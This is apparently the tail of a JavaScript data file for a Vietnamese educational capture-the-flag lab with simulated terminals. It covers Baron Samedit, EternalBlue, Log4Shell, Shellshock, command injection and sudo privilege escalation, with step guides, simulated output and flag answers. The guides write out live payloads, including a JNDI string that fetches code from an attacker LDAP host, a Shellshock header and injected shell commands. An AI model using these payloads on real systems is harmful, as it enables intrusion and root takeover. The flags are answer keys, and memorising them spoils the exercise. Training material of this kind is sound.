    h: ['Lỗi nằm ở cách sudo xử lý dấu gạch chéo ngược ở chế độ sudoedit (-s), không cần quyền sudo trước đó.', 'Kiểm tra phiên bản: sudo --version. Dưới 1.9.5p2 là dính.', 'Chạy ./baron-samedit để lên root rồi đọc /root/flag.txt.'],
    f: 'edu{baron_samedit_sudo_cve_2021_3156}' },

  { id: 'y15', cat: 'sys', lv: 3, pts: 150, t: 'EternalBlue – RCE qua SMBv1 (CVE-2017-0144)',
    d: 'Máy chủ Windows còn bật SMBv1 và chưa vá <b>MS17-010</b>. Dùng <b>EternalBlue</b> để chiếm quyền SYSTEM từ xa rồi đọc cờ trên Desktop của Administrator. Dạng <code>EDU{...}</code>.',
    puz: `$ nmap -p445 --script smb-vuln-ms17-010 10.0.20.50
PORT    STATE SERVICE
445/tcp open  microsoft-ds
Host script results:
| smb-vuln-ms17-010:
|   VULNERABLE: Remote Code Execution vulnerability in Microsoft SMBv1 (MS17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0144
$ ./eternalblue 10.0.20.50
[+] CVE-2017-0144 EternalBlue - tran bo dem trong SMBv1
[+] 10.0.20.50 bat SMBv1 va chua va MS17-010
[+] Gui loat goi SMB di dang, chen shellcode vao vung nhan...
[+] Thanh cong! Shell quyen SYSTEM tren Windows.
    C:\\> whoami
    nt authority\\system
    C:\\> type C:\\Users\\Administrator\\Desktop\\flag.txt
    EDU{eternalblue_ms17_010_smbv1}`,
    h: ['Trước khi khai thác, luôn kiểm chứng lỗ hổng bằng nmap script smb-vuln-ms17-010.', 'Kết quả VULNERABLE: MS17-010 (CVE-2017-0144) nghĩa là còn SMBv1 và chưa vá.', 'Chạy ./eternalblue <ip>; khi có shell SYSTEM thì type cờ trên Desktop của Administrator.'],
    f: 'edu{eternalblue_ms17_010_smbv1}' },

  { id: 'y16', cat: 'sys', lv: 3, pts: 150, t: 'Chuỗi tấn công: web RCE tới root',
    d: 'Bài tổng hợp nhiều bước. Một trang web có lỗi <b>command injection</b> ở tham số <code>host</code>. Hãy chiếm shell www-data, tìm manh mối để lên tài khoản có sudo, rồi dùng cấu hình sudo hớ hênh để thành root và đọc <code>/root/flag.txt</code>. Dạng <code>EDU{...}</code>.',
    puz: `$ curl -s "http://10.0.20.55/ping?host=127.0.0.1;id"
PING 127.0.0.1 (127.0.0.1): 56 data bytes
64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.03 ms
uid=33(www-data) gid=33(www-data) groups=33(www-data)
$ curl -s "http://10.0.20.55/ping?host=127.0.0.1;cat+/var/www/notes.txt"
PING 127.0.0.1 (127.0.0.1): 56 data bytes
Ghi chu trien khai: tai khoan deploy tam dung sudo khong mat khau cho /usr/bin/python3
$ sudo -l
Matching Defaults entries for www-data on web05:
    env_reset, secure_path=/usr/sbin:/usr/bin:/sbin:/bin

User www-data may run the following commands on web05:
    (root) NOPASSWD: /usr/bin/python3
$ sudo python3 -c 'import os; os.system("cat /root/flag.txt")'
EDU{web_cmd_injection_then_sudo_python_root}`,
    h: ['Chèn lệnh sau tham số host bằng dấu ; — ví dụ host=127.0.0.1;id để xem đang là ai.', 'Đọc file ghi chú triển khai (notes.txt) để biết điểm yếu cấu hình.', 'sudo -l cho thấy www-data chạy python3 bằng root không cần mật khẩu; python gọi os.system để đọc cờ. Đây là lỗi GTFOBins kinh điển.'],
    f: 'edu{web_cmd_injection_then_sudo_python_root}' },

];

/* ---------- Terminal giả lập cho từng bài ----------
   Hiện vật có dòng lệnh ("$ lệnh" hoặc "C:\...> lệnh") được tách thành cặp lệnh/kết quả.
   Hiện vật không có dòng lệnh thì khai báo ở SH: cmd = lệnh sinh ra hiện vật, file = tên tệp chứa hiện vật,
   bin = tệp nhị phân (pcap) chỉ đọc được bằng lệnh cmd. Thêm bài mới có dòng "$ lệnh" thì không cần khai báo gì. */
const SH = {
  r2: { cmd: 'whois edu-lab.example' },
  r3: { cmd: 'curl -s http://www.edu-lab.example/robots.txt' },
  r6: { file: 'hoa-don-thang2.eml' },
  s2: { cmd: 'tcpdump -nr ids-alert.pcap', bin: 'ids-alert.pcap' },
  s5: { cmd: 'tcpdump -nr scan.pcap', bin: 'scan.pcap' },
  s7: { file: 'idle-scan-ketqua.txt' },
  y1: { cmd: 'sudo grep analyst /etc/shadow' },
  y2: { file: 'dc01-security.log' },
  y6: { file: 'srv01-security.txt' },
  y8: { file: 'mft-timeline.txt' },
  // extra: tệp phụ cho cảnh thêm thật, đọc bằng cat/type.
  y7: { extra: { 'notes.txt': 'Ghi chu hop giao ban Q1\r\n- Chot so lieu doanh thu truoc 05/05\r\n- Gui bao cao cho phong Ke toan', 'budget.xlsx': null, 'q1-summary.docx': null } }
};
/* Mục tiêu (tg) và các bước làm (how) hiện trên thẻ bài; lệnh đặt trong dấu `...` thành nút bấm điền sẵn vào terminal.
   user/host: tài khoản và tên máy của terminal (mặc định student@kali). */
const GUIDE = {
  r1: { tg: 'Tên miền edu-lab.example', how: ['Tra bản ghi MX của tên miền: `dig edu-lab.example MX +short`', 'Mỗi dòng gồm độ ưu tiên và tên máy chủ mail. So sánh các dòng để tìm máy được ưu tiên.'] },
  r2: { tg: 'Tên miền edu-lab.example', how: ['Tra thông tin đăng ký: `whois edu-lab.example`', 'Tìm dòng cho biết ngày tạo tên miền.'] },
  r3: { tg: 'Website http://www.edu-lab.example', how: ['Tải tệp robots.txt của website: `curl -s http://www.edu-lab.example/robots.txt`', 'Đọc các dòng Disallow và dòng chú thích bắt đầu bằng #.'] },
  r4: { tg: 'Tên miền edu-lab.example, máy chủ DNS ns1.edu-lab.example', how: ['Yêu cầu zone transfer từ máy chủ DNS: `dig axfr edu-lab.example @ns1.edu-lab.example`', 'Lọc riêng bản ghi văn bản: `dig axfr edu-lab.example @ns1.edu-lab.example | grep TXT`', 'Chuỗi lạ trong bản ghi là Base64. Giải mã bằng `echo <chuỗi> | base64 -d`'] },
  r5: { tg: 'Tệp brochure-2025.pdf trong thư mục hiện tại', how: ['Xem các tệp đang có: `ls`', 'Đọc metadata của tệp: `exiftool brochure-2025.pdf`', 'Tìm trường cho biết ai sửa tệp lần cuối.'] },
  r6: { tg: 'Tệp email hoa-don-thang2.eml trong thư mục hiện tại', how: ['Xem toàn bộ email: `cat hoa-don-thang2.eml`', 'Lọc các dòng chuyển tiếp: `cat hoa-don-thang2.eml | grep Received`', 'Mỗi máy chủ chuyển thư thêm một dòng Received lên trên cùng. Đọc từ dưới lên để lần về nơi gửi đầu tiên.'] },
  s1: { tg: 'Máy 10.0.20.15', how: ['Quét 10 cổng phổ biến: `nmap -p 21,22,23,25,80,110,443,3306,3389,8080 10.0.20.15`', 'Đọc cột STATE. Có thể lọc bằng `| grep open`.'] },
  s2: { tg: 'Tệp ids-alert.pcap: các gói IDS bắt được khi có người quét máy 10.0.20.15', how: ['Đọc tệp gói tin: `tcpdump -nr ids-alert.pcap`', 'Xem các cờ TCP trong phần Flags [...] của gói gửi tới 10.0.20.15.'] },
  s3: { tg: 'Ba máy 10.0.20.1, 10.0.20.5 và 10.0.20.9 (cách bạn một router)', how: ['Ping từng máy: `ping -c1 10.0.20.1`, `ping -c1 10.0.20.5`, `ping -c1 10.0.20.9`', 'So sánh giá trị ttl trong các phản hồi.'] },
  s4: { tg: 'Máy 10.0.20.15, các cổng 22, 80, 8080', how: ['Quét kèm nhận diện phiên bản dịch vụ: `nmap -sV -p 22,80,8080 10.0.20.15`', 'Đọc cột VERSION của cổng 8080.'] },
  s5: { tg: 'Tệp scan.pcap: một lượt quét nhắm vào máy 10.0.20.30', how: ['Đọc tệp gói tin: `tcpdump -nr scan.pcap`', 'Theo từng cổng, xem gói gửi đi và gói máy 10.0.20.30 trả lời: [S.] là SYN/ACK, [R.] là RST.'] },
  s6: { tg: 'Máy 203.0.113.60, phía sau firewall', how: ['Quét ACK để dò luật firewall: `nmap -sA -p 21,22,25,80,443,3389 203.0.113.60`', 'Đọc cột STATE: unfiltered hoặc filtered.'] },
  s7: { tg: 'Tệp idle-scan-ketqua.txt: kết quả idle scan qua một máy zombie', how: ['Xem kết quả: `cat idle-scan-ketqua.txt`', 'Với từng cổng, lấy IP ID "sau" trừ IP ID "trước".'] },
  y1: { tg: 'Tài khoản analyst trên máy Linux hiện tại', how: ['Lấy dòng của tài khoản trong tệp mật khẩu: `sudo grep analyst /etc/shadow`', 'Xem trường thứ hai, phần nằm giữa hai dấu $ đầu tiên.'] },
  y2: { tg: 'Tệp dc01-security.log: log bảo mật của domain controller DC01', how: ['Xem log: `cat dc01-security.log`', 'Đếm số tài khoản bị thử và số lần thử trên mỗi tài khoản. Có thể lọc bằng `cat dc01-security.log | grep 4625`'] },
  y3: { tg: 'Máy Linux hiện tại', how: ['Liệt kê các file có bit SUID: `find / -perm -4000 -type f 2>/dev/null`', 'Với từng chương trình, tự hỏi: nó có thật sự cần quyền root để làm việc của mình không?'] },
  y4: { tg: 'Tài khoản webdev trên máy chủ web01', user: 'webdev', host: 'web01', how: ['Xem các lệnh được phép chạy bằng sudo: `sudo -l`', 'Tìm dòng có NOPASSWD.'] },
  y5: { tg: 'Máy trạm Windows của người dùng lan', how: ['Xem các chương trình tự chạy khi đăng nhập: `reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run`', 'Xét đường dẫn và tên file của từng mục.'] },
  y6: { tg: 'Tệp srv01-security.txt: nhật ký Security của máy chủ SRV01', how: ['Xem nhật ký: `cat srv01-security.txt`', 'Tìm sự kiện 1102 (nhật ký bị xóa) và đọc phần Subject ở dòng ngay bên dưới.'] },
  y7: { tg: 'Thư mục C:\\Shared\\Reports', how: ['Liệt kê tệp như bình thường: `dir`', 'Liệt kê cả luồng dữ liệu thay thế: `dir /r`', 'So sánh hai kết quả.'] },
  y8: { tg: 'Tệp mft-timeline.txt: dấu thời gian trích từ MFT của ổ C:', how: ['Xem bảng: `cat mft-timeline.txt`', 'So sánh cột $SI Created với cột $FN Created của từng file.'] },
  y9: { tg: 'Máy chủ 10.0.20.40', how: ['Quét phiên bản dịch vụ: `nmap -sV -p 21 10.0.20.40`', 'Tra lỗ hổng theo phiên bản tìm được: `searchsploit vsftpd 2.3.4`', 'Ghi lại tên lỗ hổng rồi tìm số hiệu CVE tương ứng.'] },
  y10: { tg: 'Máy Linux hiện tại (bạn là user analyst)', how: ['Xem mình đang là ai: `whoami`', 'Kiểm tra phiên bản pkexec: `pkexec --version`', 'Chạy mã khai thác PwnKit có sẵn: `./pwnkit`', 'Khi đã thành root, xác nhận: `id`', 'Đọc cờ: `cat /root/flag.txt`'] },
  y11: { tg: 'Máy Linux hiện tại (bạn là user student)', how: ['Xem phiên bản nhân: `uname -r`', 'Chạy mã khai thác Dirty Pipe: `./dirtypipe`', 'Xác nhận đã lên root: `id`', 'Đọc cờ: `cat /root/flag.txt`'] },
  y12: { tg: 'Máy chủ web 10.0.20.45, trang /cgi-bin/status (bash CGI)', how: ['Quét dịch vụ web: `nmap -sV -p 80 10.0.20.45`', 'Gửi payload Shellshock qua header User-Agent để đọc cờ: `curl -s -A "() { :;}; echo; /bin/cat /var/www/flag" http://10.0.20.45/cgi-bin/status`'] },
  y13: { tg: 'Ứng dụng web 10.0.20.48:8080; máy LDAP của bạn là 10.0.20.200:1389', how: ['Xem máy chủ dùng gì: `curl -s -I http://10.0.20.48:8080/`', 'Nhét chuỗi JNDI vào tham số q để kích hoạt Log4Shell: `curl -s "http://10.0.20.48:8080/search?q=${jndi:ldap://10.0.20.200:1389/exploit}"`', 'Máy chủ sẽ kết nối ra LDAP, tải và chạy payload; kết quả lệnh (gồm cờ) hiện ra.'] },
  y14: { tg: 'Máy Linux hiện tại', how: ['Kiểm tra phiên bản sudo: `sudo --version`', 'Chạy mã khai thác Baron Samedit: `./baron-samedit`', 'Khi đã thành root: `id` rồi `cat /root/flag.txt`'] },
  y15: { tg: 'Máy chủ Windows 10.0.20.50 (bật SMBv1)', how: ['Kiểm chứng lỗ hổng SMB: `nmap -p445 --script smb-vuln-ms17-010 10.0.20.50`', 'Nếu VULNERABLE, chạy mã khai thác: `./eternalblue 10.0.20.50`', 'Khi có shell SYSTEM, đọc cờ trên Desktop của Administrator.'] },
  y16: { tg: 'Trang web 10.0.20.55 có lỗi command injection ở tham số host', how: ['Chèn lệnh sau tham số host bằng dấu ; để xem quyền: `curl -s "http://10.0.20.55/ping?host=127.0.0.1;id"`', 'Đọc ghi chú triển khai: `curl -s "http://10.0.20.55/ping?host=127.0.0.1;cat+/var/www/notes.txt"`', 'Xem quyền sudo của www-data: `sudo -l`', 'Lên root bằng python (GTFOBins) và đọc cờ: `sudo python3 -c \'import os; os.system("cat /root/flag.txt")\'`'] },
};
function buildTerm(c) {
  const sh = SH[c.id] || {}, t = { os: 'linux', cwd: '~', cmds: [], files: {} };
  if (sh.file) t.files[sh.file] = c.puz;
  else if (sh.cmd) { t.cmds.push({ c: sh.cmd, o: c.puz }); if (sh.bin) t.files[sh.bin] = null; }
  else {
    let cur = null;
    for (const line of c.puz.split('\n')) {
      const lx = /^\$ (.+)$/.exec(line), wx = /^([A-Z]:\\[^>]*)> (.+)$/.exec(line);
      if (lx || wx) { if (wx) { t.os = 'win'; t.cwd = wx[1]; } cur = { c: (lx || wx)[wx ? 2 : 1].trim(), o: '' }; t.cmds.push(cur); }
      else if (cur) cur.o += (cur.o ? '\n' : '') + line;
    }
    if (!t.cmds.length) t.files['hien-vat.txt'] = c.puz;
    for (const x of t.cmds) { const ex = /^exiftool\s+(\S+)/.exec(x.c); if (ex) t.files[ex[1]] = null; }
  }
  if (sh.extra) Object.assign(t.files, sh.extra);
  const g = GUIDE[c.id] || {}; t.tg = g.tg || ''; t.how = g.how || []; if (g.user) t.user = g.user; if (g.host) t.host = g.host;
  return t;
}
for (const c of LIST) c.term = buildTerm(c);
module.exports = LIST;

